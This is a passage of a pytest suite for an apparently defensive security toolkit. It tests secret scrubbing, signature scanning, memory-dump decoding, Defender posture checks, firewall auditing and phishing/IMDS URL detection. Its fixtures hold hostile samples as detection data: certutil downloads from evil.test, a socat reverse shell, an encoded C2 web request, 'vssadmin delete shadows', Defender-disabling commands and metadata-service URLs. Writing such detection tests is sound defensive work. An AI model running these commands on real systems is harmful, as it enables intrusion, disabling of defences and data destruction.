    # 4. File entropy rejects bool chunk_size & non-finite/bool/out-of-range thresholds cleanly
    assert execute_file_entropy_triage("a.bin", chunk_size=True)["status"] == "error"  # type: ignore[arg-type]
    assert execute_file_entropy_triage("a.bin", threshold=float("nan"))["status"] == "error"
    assert execute_file_entropy_triage("a.bin", threshold=True)["status"] == "error"  # type: ignore[arg-type]
    assert execute_file_entropy_triage("a.bin", threshold=9.0)["status"] == "error"


def test_cycle307_privacy_0_8_yara_empty_quotes_memdump_ps_eq_hash_symlink_and_canary_sanitize(tmp_path):
    import base64
    from blue_team_defense.tools._privacy import sanitize_ioc_text
    from blue_team_defense.tools.decoy_canary_generator import execute_decoy_canary_generator
    from blue_team_defense.tools.hash_integrity_baseline import execute_hash_integrity_baseline
    from blue_team_defense.tools.memory_dump_string_extractor import (
        _decode_ps_from_string,
        execute_memory_dump_string_extractor,
    )
    from blue_team_defense.tools.yara_rule_scanner import execute_yara_rule_scanner

    assert "local=0.1.2.3" in sanitize_ioc_text("local=0.1.2.3")

    y_dir = tmp_path / "yara_quotes"
    y_dir.mkdir()
    (y_dir / "ev.bat").write_text('ce""rtutil.exe -u\'\'rlcache -f http://evil.test/x\nmi""mikatz', encoding="utf-8")
    y_res = execute_yara_rule_scanner(str(y_dir), include_info=False)
    ids = {m["signature_id"] for m in y_res["flagged_files"][0]["matches"]}
    assert {"SUSP_LOLBIN_STAGER", "SUSP_LSASS_CREDENTIAL_DUMP"} <= ids

    b64 = base64.b64encode("vssadmin delete shadows".encode("utf-16-le")).decode("ascii")
    assert _decode_ps_from_string(f'p""owershell -enc={b64}') == "vssadmin delete shadows"
    assert execute_memory_dump_string_extractor("missing.bin", min_length=True)["status"] == "error"  # type: ignore[arg-type]
    assert execute_memory_dump_string_extractor("missing.bin", max_results=False)["status"] == "error"  # type: ignore[arg-type]

    canary_dir = tmp_path / "203.0.113.55"
    c_res = execute_decoy_canary_generator("txt", output_path=str(canary_dir / "decoy.txt"), canary_token="TOK1")
    assert c_res["status"] == "success"
    assert "203.0.113.55" not in c_res["output_path"]
    assert "[REDACTED-IP]" in c_res["output_path"]

    base_res = execute_hash_integrity_baseline(directory=str(y_dir), baseline_file=str(tmp_path / "base.json"), mode="create")
    assert base_res["status"] == "success"


def test_cycle331_privacy_atomic_io_streaming_entropy_symlink_and_pdf_canary_guards(monkeypatch, tmp_path, capsys):
    """Verify Cycle #331 extended secret scrubbing, atomic I/O, streaming O(256) entropy, hyphen quote deobfuscation, and symlink/PDF canary guards."""
    import base64
    import json
    import os
    from types import SimpleNamespace
    from blue_team_defense.tools._privacy import (
        atomic_write_text,
        is_symlink_or_reparse,
        sanitize_ioc_text,
    )
    from blue_team_defense.tools import decoy_canary_generator as decoy_mod
    from blue_team_defense.tools import file_entropy_triage as ent_mod
    from blue_team_defense.tools import hash_integrity_baseline as hib_mod
    from blue_team_defense.tools import memory_dump_string_extractor as mem_mod
    from blue_team_defense.tools import password_entropy_auditor as pwd_mod
    from blue_team_defense.tools import yara_rule_scanner as yara_mod

    # 1. Extended KV secrets + NTFS junction vs OneDrive tag logic + atomic_write_text symlink block
    sample_secrets = "x_auth_token=tok_bt99 db_password=db_bt88 proxy_pass=px_bt77 smtp_password=sm_bt66"
    scrubbed = sanitize_ioc_text(sample_secrets)
    assert sanitize_ioc_text(scrubbed) == scrubbed
    for secret in ("tok_bt99", "db_bt88", "px_bt77", "sm_bt66"):
        assert secret not in scrubbed

    monkeypatch.setattr(os.path, "islink", lambda _p: False)
    monkeypatch.setattr(os, "lstat", lambda _p: SimpleNamespace(st_mode=0, st_file_attributes=0x400, st_reparse_tag=0xA0000003))
    assert is_symlink_or_reparse(tmp_path / "junction") is True
    monkeypatch.setattr(os, "lstat", lambda _p: SimpleNamespace(st_mode=0, st_file_attributes=0x400, st_reparse_tag=0x9000101A))
    assert is_symlink_or_reparse(tmp_path / "onedrive_cloud") is False

    monkeypatch.setattr("blue_team_defense.tools._privacy.is_symlink_or_reparse", lambda _p: True)
    with pytest.raises(ValueError, match="symlink"):
        atomic_write_text(tmp_path / "link.txt", "blocked")
    monkeypatch.setattr("blue_team_defense.tools._privacy.is_symlink_or_reparse", lambda _p: False)

    # 2. Streaming O(256) entropy matches whole-payload calculate_shannon_entropy & enforces symlink/size caps
    payload = (b"AlphaBetaGamma0123456789" * 150) + bytes(range(256))
    bin_file = tmp_path / "sample.bin"
    bin_file.write_bytes(payload)
    tri_res = ent_mod.execute_file_entropy_triage(str(bin_file), chunk_size=256)
    assert tri_res["status"] == "success"
    assert tri_res["overall_entropy"] == ent_mod.calculate_shannon_entropy(payload)

    monkeypatch.setattr(ent_mod, "is_symlink_or_reparse", lambda _p: True)
    assert ent_mod.execute_file_entropy_triage(str(bin_file))["status"] == "error"
    monkeypatch.setattr(ent_mod, "is_symlink_or_reparse", lambda _p: False)
    monkeypatch.setattr(ent_mod, "_MAX_TRIAGE_BYTES", 100)
    assert "exceeds maximum triage size" in ent_mod.execute_file_entropy_triage(str(bin_file))["message"]

    # 3. Hash baseline atomic write & symlink target directory guard + Canary PDF injection/symlink guards
    work_dir = tmp_path / "work"
    work_dir.mkdir()
    (work_dir / "file.txt").write_text("integrity", encoding="utf-8")
    manifest_path = tmp_path / "manifest.json"
    ok_base = hib_mod.execute_hash_integrity_baseline(directory=str(work_dir), baseline_file=str(manifest_path), mode="create")
    assert ok_base["status"] == "success"
    assert "file.txt" in json.loads(manifest_path.read_text(encoding="utf-8"))

    monkeypatch.setattr(hib_mod, "_is_reparse_or_symlink", lambda p: os.path.abspath(p) == os.path.abspath(str(work_dir)))
    assert "symlink" in hib_mod.execute_hash_integrity_baseline(directory=str(work_dir), mode="verify")["message"].lower()

    with pytest.raises(ValueError, match="PDF delimiters"):
        decoy_mod.execute_decoy_canary_generator("pdf", output_path=str(tmp_path / "bad.pdf"), canary_token="TOK) (/Type /JS")
    monkeypatch.setattr(decoy_mod, "is_symlink_or_reparse", lambda _p: True)
    with pytest.raises(ValueError, match="symlink"):
        decoy_mod.execute_decoy_canary_generator("txt", output_path=str(tmp_path / "link.txt"), canary_token="SAFE_TOK")

    # 4. YARA + memory dump hyphen-adjacent quote deobfuscation & symlink root rejection
    cmd = "Invoke-WebRequest http://198.51.100.88/c2"
    b64 = base64.b64encode(cmd.encode("utf-16-le")).decode("ascii")
    assert mem_mod._decode_ps_from_string(f'powershell -""enc={b64}') == cmd
    monkeypatch.setattr(mem_mod, "is_symlink_or_reparse", lambda _p: True)
    assert "symlink" in mem_mod.execute_memory_dump_string_extractor(str(bin_file))["message"].lower()

    (work_dir / "lol.cmd").write_text("Set-MpPreference -''DisableRealtimeMonitoring $true\nc`ertutil.exe -''urlcache -f http://evil.test/z", encoding="utf-8")
    y_hits = yara_mod.execute_yara_rule_scanner(str(work_dir), include_info=False)
    hit_ids = {m["signature_id"] for f in y_hits["flagged_files"] for m in f["matches"]}
    assert {"SUSP_DEFENDER_SHADOW_TAMPER", "SUSP_LOLBIN_STAGER"} <= hit_ids

    monkeypatch.setattr(yara_mod, "_is_reparse_or_symlink", lambda _p: True)
    with pytest.raises(ValueError, match="symlink"):
        yara_mod.execute_yara_rule_scanner(str(work_dir))

    # 5. Password generator bounds check (bool/oversized) & clean CLI exit 1
    with pytest.raises(ValueError):
        pwd_mod.execute_password_entropy_auditor(generate_length=True)  # type: ignore[arg-type]
    with pytest.raises(ValueError):
        pwd_mod.execute_password_entropy_auditor(generate_length=2048)
    assert pwd_mod.main(["--generate", "2"]) == 1
    assert "between 4 and 1024" in capsys.readouterr().err


def test_cycle358_nonnumeric_port_extended_secrets_ancestor_guards_and_lolbin_yara(
    tmp_path, monkeypatch
):
    import os
    import stat
    from types import SimpleNamespace
    import blue_team_defense.tools._privacy as priv
    import blue_team_defense.tools.hash_integrity_baseline as hib_mod
    import blue_team_defense.tools.memory_dump_string_extractor as mem_mod
    import blue_team_defense.tools.yara_rule_scanner as yara_mod

    # 1. nonnumeric port + extended secrets + non-str guards + idempotency
    raw = (
        "InvalidURL: nonnumeric port: 'alice:SuperPass99@198.51.100.42' "
        "session_token=s1 id_token=i2 csrf_token=c3 X-CSRF-Token: xc4"
    )
    once = priv.sanitize_ioc_text(raw)
    for leak in ("alice", "SuperPass99", "198.51.100.42", "s1", "i2", "c3", "xc4"):
        assert leak not in once
    assert "[REDACTED-IP]" in once
    assert "[REDACTED-SECRET]" in once
    assert priv.sanitize_ioc_text(once) == once
    assert priv.sanitize_ioc_text(None) == ""  # type: ignore[arg-type]
    assert priv.sanitize_ioc_text(12345) == "12345"  # type: ignore[arg-type]
    assert priv.is_public_ip(None) is False  # type: ignore[arg-type]

    # 2. YARA MSDT / nc/socat reverse shell detection rule
    scan_dir = tmp_path / "yara_dir"
    scan_dir.mkdir()
    (scan_dir / "stage.cmd").write_text("ms-msdt:/id PCWDiagnostic\nsocat TCP4:198.51.100.2:4444 EXEC:/bin/sh", encoding="utf-8")
    y_res = yara_mod.execute_yara_rule_scanner(str(scan_dir), include_info=False)
    hit_ids = {m["signature_id"] for f in y_res["flagged_files"] for m in f["matches"]}
    assert "SUSP_LOLBIN_URI_OR_REVSHELL" in hit_ids

    # 3. Ancestor NTFS junction guards across atomic_write_text, hash baseline, YARA, and mem extractor
    parent_dir = tmp_path / "bt_parent"
    sub_dir = parent_dir / "nested"
    sub_dir.mkdir(parents=True)
    bin_f = sub_dir / "dump.bin"
    bin_f.write_bytes(b"clean binary strings 1234")
    out_f = sub_dir / "out.txt"
    assert priv.has_symlink_or_reparse_ancestor(out_f) is False

    real_lstat = os.lstat

    def _onedrive_lstat(path_arg, *args, **kwargs):
        if os.fspath(path_arg) == str(parent_dir):
            return SimpleNamespace(st_mode=stat.S_IFDIR | 0o755, st_file_attributes=0x400, st_reparse_tag=0x9000101A)
        return real_lstat(path_arg, *args, **kwargs)

    with monkeypatch.context() as mp:
        mp.setattr(os, "lstat", _onedrive_lstat)
        assert priv.has_symlink_or_reparse_ancestor(out_f) is False

    def _junction_parent_lstat(path_arg, *args, **kwargs):
        if os.fspath(path_arg) == str(parent_dir):
            return SimpleNamespace(st_mode=stat.S_IFDIR | 0o755, st_file_attributes=0x400, st_reparse_tag=0xA0000003)
        return real_lstat(path_arg, *args, **kwargs)

    with monkeypatch.context() as mp:
        mp.setattr(os, "lstat", _junction_parent_lstat)
        assert priv.has_symlink_or_reparse_ancestor(out_f) is True
        with pytest.raises(ValueError, match="symlink/reparse"):
            priv.atomic_write_text(out_f, "blocked")
        assert "symlink/reparse" in hib_mod.execute_hash_integrity_baseline(directory=str(sub_dir))["message"].lower()
        assert "symlink/reparse" in mem_mod.execute_memory_dump_string_extractor(str(bin_f))["message"].lower()
        with pytest.raises(ValueError, match="symlink/reparse"):
            yara_mod.execute_yara_rule_scanner(str(sub_dir))


def test_cycle_386_zone_ipv6_xsrf_and_cloud_imds_phishing_ssrf_detection() -> None:
    """Verify %zone IPv6 & XSRF scrubbing in _privacy plus cloud IMDS/SSRF phishing indicator detection."""
    import pytest
    import blue_team_defense.tools._privacy as priv
    from blue_team_defense.tools.phishing_link_defanger import (
        analyze_phishing_indicators,
        execute_phishing_link_defanger,
    )

    assert priv.is_public_ip("[2001:db8::1%eth0]") is True
    assert priv.is_public_ip("[fe80::1%eth0]") is False

    sample = "v6=[2001:db8::1%eth0] bare=2001:db8::2%wlan0 lan=[fe80::1%eth0] X-XSRF-Token: xsrfVal1 csrftoken=csrfTok2 x_xsrf_token=xTok3"
    once = priv.sanitize_ioc_text(sample, redact_ips=True)
    assert once == priv.sanitize_ioc_text(once, redact_ips=True)
    assert "v6=[REDACTED-IP]" in once
    assert "bare=[REDACTED-IP]" in once
    assert "lan=[fe80::1%eth0]" in once
    for leak in ("2001:db8::1", "2001:db8::2", "xsrfVal1", "csrfTok2", "xTok3"):
        assert leak not in once

    with pytest.raises(ValueError, match="string"):
        analyze_phishing_indicators(12345)  # type: ignore[arg-type]

    for imds_url in (
        "http://168.63.129.16/machine/?comp=goalstate",
        "http://192.0.0.192/opc/v2/instance/",
        "http://metadata.azure.internal/metadata/instance",
        "http://metadata.tencentyun.com/latest/meta-data/",
        "http://0xa9fea9fe/latest/meta-data/",
        "http://[::ffff:169.254.169.254]/latest/meta-data/",
    ):
        inds = analyze_phishing_indicators(imds_url)
        assert any("IMDS" in item for item in inds)

    res = execute_phishing_link_defanger(input_url="http://168.63.129.16/machine")
    assert res["suspicious_count"] == 1
    assert any("IMDS" in ind for ind in res["records"][0]["phishing_indicators"])


def test_cycle_410_apikey_stat_guard_defender_unavailable_yara_and_baseline_cap(tmp_path, monkeypatch) -> None:
    """Verify ApiKey/Api-Key scrubbing, stat.S_ISLNK getattr guard, Defender empty JSON unavailable state, YARA symlink guard, and 32 MiB baseline cap."""
    import os
    from types import SimpleNamespace
    import blue_team_defense.tools._privacy as priv
    from blue_team_defense.tools import defender_posture_checker, hash_integrity_baseline, yara_rule_scanner

    sample = (
        "Authorization: ApiKey Secret~Key_987654 "
        "Proxy-Authorization: Api-Key Proxy~Secret_1234 "
        "standalone ApiKey standAlone~Key12345 "
        "--api-key cliSecret99"
    )
    once = priv.sanitize_ioc_text(sample)
    assert once == priv.sanitize_ioc_text(once)
    for leak in ("Secret~Key_987654", "Proxy~Secret_1234", "standAlone~Key12345", "cliSecret99"):
        assert leak not in once

    probe = tmp_path / "p.txt"
    probe.write_text("Invoke-RestMethod http://example.com", encoding="utf-8")
    with monkeypatch.context() as mp:
        mp.setattr(os.path, "islink", lambda _p: False)
        mp.setattr(os, "lstat", lambda _p: SimpleNamespace(st_file_attributes=0))
        assert priv.is_symlink_or_reparse(probe) is False
        mp.setattr(priv.os, "islink", lambda _p: True, raising=False)
        mp.setattr(yara_rule_scanner, "is_symlink_or_reparse", lambda _p: True)
        assert yara_rule_scanner.scan_file_for_signatures(str(probe), yara_rule_scanner.DEFAULT_SIGNATURES) == []

    with monkeypatch.context() as mp:
        mp.setattr(
            defender_posture_checker.subprocess,
            "run",
            lambda *a, **k: SimpleNamespace(returncode=0, stdout="{}", stderr=""),
        )
        empty_def = defender_posture_checker.query_windows_defender()
        assert empty_def["status"] == "unavailable"
        assert empty_def["realtime_protection"] is None

    baseline_path = tmp_path / "big_baseline.json"
    baseline_path.write_text("{}", encoding="utf-8")
    real_open = open
    class _BigJson:
        def __enter__(self): return self
        def __exit__(self, *a): return False
        def read(self, n=-1): return "{" * (32 * 1024 * 1024 + 1)
    with monkeypatch.context() as mp:
        mp.setattr("builtins.open", lambda *a, **k: _BigJson() if a[0] == str(baseline_path) else real_open(*a, **k))
        chk = hash_integrity_baseline.execute_hash_integrity_baseline(str(tmp_path), str(baseline_path), mode="verify")
        assert chk["status"] == "error"
        assert "32 MiB" in chk["message"]


def test_cycle_434_hyphen_prose_cli_flags_failclosed_symlink_and_safe_file_io(tmp_path, monkeypatch) -> None:
    """Verify hyphenated prose preservation, single/double CLI flag scrubbing, fail-closed lstat, and TOCTOU/non-regular file guards."""
    import os
    import stat
    from types import SimpleNamespace
    import blue_team_defense.tools._privacy as priv
    from blue_team_defense.tools import (
        file_entropy_triage,
        hash_integrity_baseline,
        memory_dump_string_extractor,
        yara_rule_scanner,
    )

    sample = (
        "prose: non-bearer header, non-basic item, non-token value, non-api-key header, non-secret value | "
        "-api-key cliTok1 -token=cliTok2 --secret cliTok3 token=ApiKey Secret~Auth99"
    )
    once = priv.sanitize_ioc_text(sample)
    assert once == priv.sanitize_ioc_text(once)
    for kept in ("non-bearer header", "non-basic item", "non-token value", "non-api-key header", "non-secret value", "token=ApiKey [REDACTED-SECRET]"):
        assert kept in once
    for leak in ("cliTok1", "cliTok2", "cliTok3", "Secret~Auth99"):
        assert leak not in once

    assert priv.is_symlink_or_reparse(None) is True  # type: ignore[arg-type]
    assert priv.is_symlink_or_reparse("   ") is True
    assert priv.is_symlink_or_reparse("bad\x00path") is True
    assert priv.is_symlink_or_reparse(tmp_path / "does_not_exist_yet.txt") is False

    fifo_stub = SimpleNamespace(st_mode=stat.S_IFIFO | 0o600, st_file_attributes=0, st_ino=101, st_dev=1, st_size=12)
    reg_stub = SimpleNamespace(st_mode=stat.S_IFREG | 0o644, st_file_attributes=0, st_ino=202, st_dev=1, st_size=12)
    sample_file = tmp_path / "artifact.bin"
    sample_file.write_bytes(b"MZ" + b"A" * 64)

    with monkeypatch.context() as mp:
        mp.setattr(os, "lstat", lambda _p: (_ for _ in ()).throw(PermissionError("denied")))
        assert priv.is_symlink_or_reparse(sample_file) is True

    with monkeypatch.context() as mp:
        mp.setattr(os.path, "islink", lambda _p: False)
        mp.setattr(priv, "is_symlink_or_reparse", lambda _p: False)
        mp.setattr(priv, "has_symlink_or_reparse_ancestor", lambda _p: False)
        mp.setattr(os, "lstat", lambda _p: fifo_stub)
        with pytest.raises(ValueError, match="non-regular"):
            priv.read_safe_bytes_file(sample_file, max_bytes=1024)
        assert hash_integrity_baseline.hash_file_sha256(str(sample_file)) is None
        assert file_entropy_triage.execute_file_entropy_triage(str(sample_file))["status"] == "error"
        assert memory_dump_string_extractor.execute_memory_dump_string_extractor(str(sample_file))["status"] == "error"
        assert yara_rule_scanner.scan_file_for_signatures(str(sample_file), yara_rule_scanner.DEFAULT_SIGNATURES) == []

    with monkeypatch.context() as mp:
        mp.setattr(os.path, "islink", lambda _p: False)
        mp.setattr(priv, "is_symlink_or_reparse", lambda _p: False)
        mp.setattr(priv, "has_symlink_or_reparse_ancestor", lambda _p: False)
        mp.setattr(os, "lstat", lambda _p: reg_stub)
        mp.setattr(os, "fstat", lambda _fd: SimpleNamespace(st_mode=stat.S_IFREG | 0o644, st_ino=999, st_dev=1, st_size=66))
        with pytest.raises(ValueError, match="concurrently"):
            priv.read_safe_text_file(sample_file, max_bytes=1024)

    with monkeypatch.context() as mp:
        mp.setattr(file_entropy_triage, "has_symlink_or_reparse_ancestor", lambda _p: True)
        ent_anc = file_entropy_triage.execute_file_entropy_triage(str(sample_file))
        assert ent_anc["status"] == "error"
        mp.setattr(yara_rule_scanner, "has_symlink_or_reparse_ancestor", lambda _p: True)
        assert yara_rule_scanner.scan_file_for_signatures(str(sample_file), yara_rule_scanner.DEFAULT_SIGNATURES) == []


def test_cycle_459_hyphen_prose_defender_yara_subprotection_and_nonregular_guards(tmp_path, monkeypatch) -> None:
    """Verify hyphenated prose after Basic/Token/ApiKey, expanded Defender YARA & memdump tamper rules, TamperProtection degradation, and directory non-regular checks."""
    import json as json_mod
    from types import SimpleNamespace
    import blue_team_defense.tools._privacy as priv
    from blue_team_defense.tools import (
        defender_posture_checker,
        file_entropy_triage,
        memory_dump_string_extractor,
        yara_rule_scanner,
    )

    # 1. Hyphenated English prose after basic/token/apikey/api-key must NOT trigger false redaction, while real tokens still redact.
    prose_and_tokens = (
        "notes: basic check-up complete, token pre-flight passed, api-key read-only mode | "
        "real Basic Secret-Auth99 token dXNlcjpwYXNzd29yZA apikey ab_cd12"
    )
    scrubbed = priv.sanitize_ioc_text(prose_and_tokens)
    assert scrubbed == priv.sanitize_ioc_text(scrubbed)
    for kept in ("basic check-up complete", "token pre-flight passed", "api-key read-only mode"):
        assert kept in scrubbed
    for secret in ("Secret-Auth99", "dXNlcjpwYXNzd29yZA", "ab_cd12"):
        assert secret not in scrubbed

    # 2. YARA & memory dump extractor detect Defender -DisableIOAVProtection, -ExclusionPath, registry tampering, and bcdedit.
    tamper_ps = tmp_path / "defender_tamper.ps1"
    tamper_ps.write_text(
        "Set-MpPreference -DisableIOAVProtection $true\n"
        "Add-MpPreference -ExclusionPath C:\\Temp\n"
        "reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection\" /v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f\n"
        "bcdedit.exe /set {default} recoveryenabled No\n",
        encoding="utf-8",
    )
    yara_hits = yara_rule_scanner.scan_file_for_signatures(str(tamper_ps), yara_rule_scanner.DEFAULT_SIGNATURES)
    assert any(h["signature_id"] == "SUSP_DEFENDER_SHADOW_TAMPER" for h in yara_hits)

    for cmd_sample in (
        "Set-MpPreference -DisableArchiveScanning $true",
        "Add-MpPreference -ExclusionProcess payload.exe",
        "reg.exe add HKLM\\SOFTWARE\\Microsoft\\Windows Defender /v DisableAntiSpyware /d 1",
    ):
        probe_file = tmp_path / "probe.txt"
        probe_file.write_text(cmd_sample, encoding="utf-8")
        hits = yara_rule_scanner.scan_file_for_signatures(str(probe_file), yara_rule_scanner.DEFAULT_SIGNATURES)
        assert any(h["signature_id"] == "SUSP_DEFENDER_SHADOW_TAMPER" for h in hits), cmd_sample

    mem_res = memory_dump_string_extractor.execute_memory_dump_string_extractor(str(tamper_ps))
    assert mem_res["status"] == "success"
    susp = " ".join(mem_res["indicators"]["suspicious_indicators"])
    assert "DisableIOAVProtection" in susp
    assert "Add-MpPreference" in susp
    assert "bcdedit.exe" in susp

    # 3. Defender sub-protection tampering (TamperProtection=False) marks status=degraded and exposes antispyware_enabled + unavailable parity.
    def fake_tampered_defender(*args, **kwargs):
        cmd_str = " ".join(args[0]) if isinstance(args[0], (list, tuple)) else str(args[0])
        if "Get-MpComputerStatus" in cmd_str:
            return SimpleNamespace(
                returncode=0,
                stdout=json_mod.dumps(
                    {
                        "RealTimeProtectionEnabled": True,
                        "AntivirusEnabled": True,
                        "AntispywareEnabled": True,
                        "BehaviorMonitorEnabled": True,
                        "IoavProtectionEnabled": True,
                        "IsTamperProtected": False,
                    }
                ),
            )
        if "RunAsPPL" in cmd_str:
            return SimpleNamespace(returncode=0, stdout=json_mod.dumps({"RunAsPPL": 1, "UseLogonCredential": 0}))
        return SimpleNamespace(returncode=0, stdout="Domain State ON\nPublic State ON\n")

    with monkeypatch.context() as mp:
        mp.setattr(defender_posture_checker.platform, "system", lambda: "Windows")
        mp.setattr(defender_posture_checker.subprocess, "run", fake_tampered_defender)
        degraded_def = defender_posture_checker.execute_defender_posture_checker()
        assert degraded_def["defender"]["antispyware_enabled"] is True
        assert degraded_def["defender"]["tamper_protection"] is False
        assert degraded_def["defender"]["status"] == "degraded"
        assert degraded_def["overall_posture_score"] == 50
        assert degraded_def["posture_grade"] == "MODERATE"

        mp.setattr(defender_posture_checker.subprocess, "run", lambda *a, **k: (_ for _ in ()).throw(OSError("denied")))
        unavail_def = defender_posture_checker.query_windows_defender()
        assert unavail_def["antispyware_enabled"] is None
        assert unavail_def["tamper_protection"] is None

    # 4. Non-regular path (directory) and missing file differentiation without pre-isfile symlink race.
    ent_dir = file_entropy_triage.execute_file_entropy_triage(str(tmp_path))
    assert ent_dir["status"] == "error"
    assert "non-regular" in ent_dir["message"]

    mem_dir = memory_dump_string_extractor.execute_memory_dump_string_extractor(str(tmp_path))
    assert mem_dir["status"] == "error"
    assert "non-regular" in mem_dir["message"]

    ent_missing = file_entropy_triage.execute_file_entropy_triage(str(tmp_path / "absent.bin"))
    assert ent_missing["status"] == "error"
    assert "not found" in ent_missing["message"].lower()

    mem_missing = memory_dump_string_extractor.execute_memory_dump_string_extractor(str(tmp_path / "absent.bin"))
    assert mem_missing["status"] == "error"
    assert "not found" in mem_missing["message"].lower()


def test_cycle_480_hyphen_prose_kv_defender_alerts_and_firewall_ports(monkeypatch) -> None:
    """Verify non-secret=keepme preservation, hyphen-compound secret redaction, Defender alert surfacing, and SNMP/NFS/Memcached firewall checks."""
    from types import SimpleNamespace
    import json as json_mod
    from blue_team_defense.tools._privacy import sanitize_ioc_text
    from blue_team_defense.tools import defender_posture_checker, firewall_rule_auditor

    sample = (
        "non-secret=keepme non-token=safe non-password=keep non-auth=keep "
        "basic check-up complete token pre-flight passed api-key read-only mode "
        "node[foo-Bearer tokNode88] Basic Secret-Auth99 Api-Key ab_cd12 "
        "app-token=\"HyphenTok88\" helper-203.0.113.77-token=secretVal99.cmd secret=RealPass12"
    )
    cleaned = sanitize_ioc_text(sample)
    assert sanitize_ioc_text(cleaned) == cleaned
    for kept in (
        "non-secret=keepme",
        "non-token=safe",
        "non-password=keep",
        "non-auth=keep",
        "basic check-up complete",
        "token pre-flight passed",
        "api-key read-only mode",
    ):
        assert kept in cleaned
    for leak in ("tokNode88", "Secret-Auth99", "ab_cd12", "HyphenTok88", "secretVal99", "RealPass12", "203.0.113.77"):
        assert leak not in cleaned
    assert "node[foo-Bearer [REDACTED-SECRET]]" in cleaned
    assert 'app-token="[REDACTED-SECRET]"' in cleaned
    assert "helper-[REDACTED-IP]-token=[REDACTED-SECRET]" in cleaned
    assert "secret=[REDACTED-SECRET]" in cleaned

    def _fake_defender_run(cmd, **_kw):
        joined = " ".join(cmd)
        if "Get-MpComputerStatus" in joined:
            return SimpleNamespace(
                returncode=0,
                stdout=json_mod.dumps(
                    {
                        "RealTimeProtectionEnabled": True,
                        "AntivirusEnabled": True,
                        "AntispywareEnabled": True,
                        "BehaviorMonitorEnabled": False,
                        "IoavProtectionEnabled": False,
                        "IsTamperProtected": False,
                    }
                ),
            )
        if "UseLogonCredential" in joined:
            return SimpleNamespace(returncode=0, stdout=json_mod.dumps({"RunAsPPL": 0, "UseLogonCredential": 1}))
        return SimpleNamespace(returncode=0, stdout="Domain State ON\nPublic State ON\n")

    with monkeypatch.context() as mp:
        mp.setattr(defender_posture_checker.platform, "system", lambda: "Windows")
        mp.setattr(defender_posture_checker.subprocess, "run", _fake_defender_run)
        posture = defender_posture_checker.execute_defender_posture_checker()
        joined_alerts = " | ".join(posture["alerts"])
        assert "Tamper Protection" in joined_alerts
        assert "Behavior Monitoring" in joined_alerts
        assert "IOAV" in joined_alerts
        assert "RunAsPPL" in joined_alerts
        assert "WDigest" in joined_alerts

    fw_res = firewall_rule_auditor.execute_firewall_rule_auditor(
        rules_override=[
            {
                "Rule Name": "Exposed Cache/NFS/SNMP",
                "Direction": "In",
                "Action": "Allow",
                "Enabled": "Yes",
                "LocalPort": "161, 2049, 11211",
                "RemoteIP": "0.0.0.0/0.0.0.0",
            }
        ]
    )
    assert fw_res["highest_severity"] == "HIGH"
    flags = " | ".join(fw_res["permissive_rules"][0]["flags"])
    assert "161/SNMP" in flags
    assert "2049/NFS" in flags
    assert "11211/Memcached" in flags


def test_cycle_501_phishing_query_scrub_redirects_defender_sig_age_and_firewall_broad_cidrs(
    monkeypatch,
) -> None:
    """Verify URL query secret scrubbing, backslash/ms-cxh phishing rules, Defender stale signatures/Credential Guard, and broad firewall CIDRs."""
    import json as json_mod
    from types import SimpleNamespace
    from blue_team_defense.tools import (
        defender_posture_checker,
        firewall_rule_auditor,
        phishing_link_defanger,
    )

    # 1. URL query secret scrubbing preserves non-secret params without leaking secrets
    raw_url = "https://portal.example.org/cb?token=TokSecret88&utm_source=mail&next=ok&ip=198.51.100.77"
    defanged = phishing_link_defanger.defang_url_string(raw_url, redact_ips=True, strip_tracking=True)
    stripped = phishing_link_defanger.strip_tracking_parameters(raw_url, redact_ips=True)
    for out in (defanged, stripped):
        assert "TokSecret88" not in out
        assert "198.51.100.77" not in out
        assert "token=[REDACTED-SECRET]" in out
        assert "next=ok" in out
        assert "ip=[REDACTED-IP]" in out
        assert "utm_source" not in out

    # 2. Backslash/scheme open-redirect evasion and ms-cxh URL extraction
    redir_inds = phishing_link_defanger.analyze_phishing_indicators("https://app.example.org/auth?goto=/\\evil.example")
    assert any("open-redirect" in i.lower() and "goto" in i for i in redir_inds)
    urls = phishing_link_defanger._extract_urls_from_text("Click ms-cxh://tenant/enroll or https://203.0.113.10/login")
    assert len(urls) == 2 and urls[0].startswith("ms-cxh://")
    assert any("dangerous non-HTTP" in i for i in phishing_link_defanger.analyze_phishing_indicators(urls[0]))

    # 3. Defender stale signature age + Credential Guard signal evaluation
    def _fake_def(cmd, **_kw):
        joined = " ".join(cmd)
        if "Get-MpComputerStatus" in joined:
            return SimpleNamespace(
                returncode=0,
                stdout=json_mod.dumps(
                    {
                        "RealTimeProtectionEnabled": True,
                        "AntivirusEnabled": True,
                        "AntispywareEnabled": True,
                        "BehaviorMonitorEnabled": True,
                        "IoavProtectionEnabled": True,
                        "IsTamperProtected": True,
                        "AntivirusSignatureAge": 14,
                    }
                ),
            )
        if "UseLogonCredential" in joined:
            return SimpleNamespace(returncode=0, stdout=json_mod.dumps({"RunAsPPL": 1, "UseLogonCredential": 0}))
        return SimpleNamespace(returncode=0, stdout="Domain State ON\nPublic State ON\n")

    with monkeypatch.context() as mp:
        mp.setattr(defender_posture_checker.platform, "system", lambda: "Windows")
        mp.setattr(defender_posture_checker.subprocess, "run", _fake_def)
        posture = defender_posture_checker.execute_defender_posture_checker()
        assert posture["defender"]["signature_age_days"] == 14
        assert any("stale (14 days old" in a for a in posture["alerts"])
    cg = defender_posture_checker.evaluate_credential_guard_signals(1, 0, credential_guard_running=False)
    assert cg["status"] == "advisory"
    assert any("Credential Guard" in a for a in cg["advisories"])

    # 4. Firewall broad public CIDR + Docker/Elasticsearch ports + Enabled=true
    fw = firewall_rule_auditor.execute_firewall_rule_auditor(
        rules_override=[
            {
                "Rule Name": "Broad Docker & ES",
                "Direction": "In",
                "Action": "Allow",
                "Enabled": "true",
                "LocalPort": "2375, 9200",
                "RemoteIP": "198.0.0.0/8",
            }
        ]
    )
    assert fw["permissive_rules_flagged_count"] == 1
    flags = " | ".join(fw["permissive_rules"][0]["flags"])
    assert "/8" in flags
    assert "2375/Docker-API" in flags
    assert "9200/Elasticsearch" in flags








def test_usb_forensics_non_windows_never_reports_a_successful_empty_scan(monkeypatch):
    """On non-Windows hosts the tool must say it could not read USB history."""
    import platform

    monkeypatch.setattr(platform, "system", lambda: "Linux")
    res = execute_usb_storage_forensics()
    assert res["status"] == "unsupported_platform"
    assert res["data_available"] is False
    assert res["devices_found_count"] == 0
    assert res["usb_devices"] == []
    assert "Windows-only" in res["reason"]

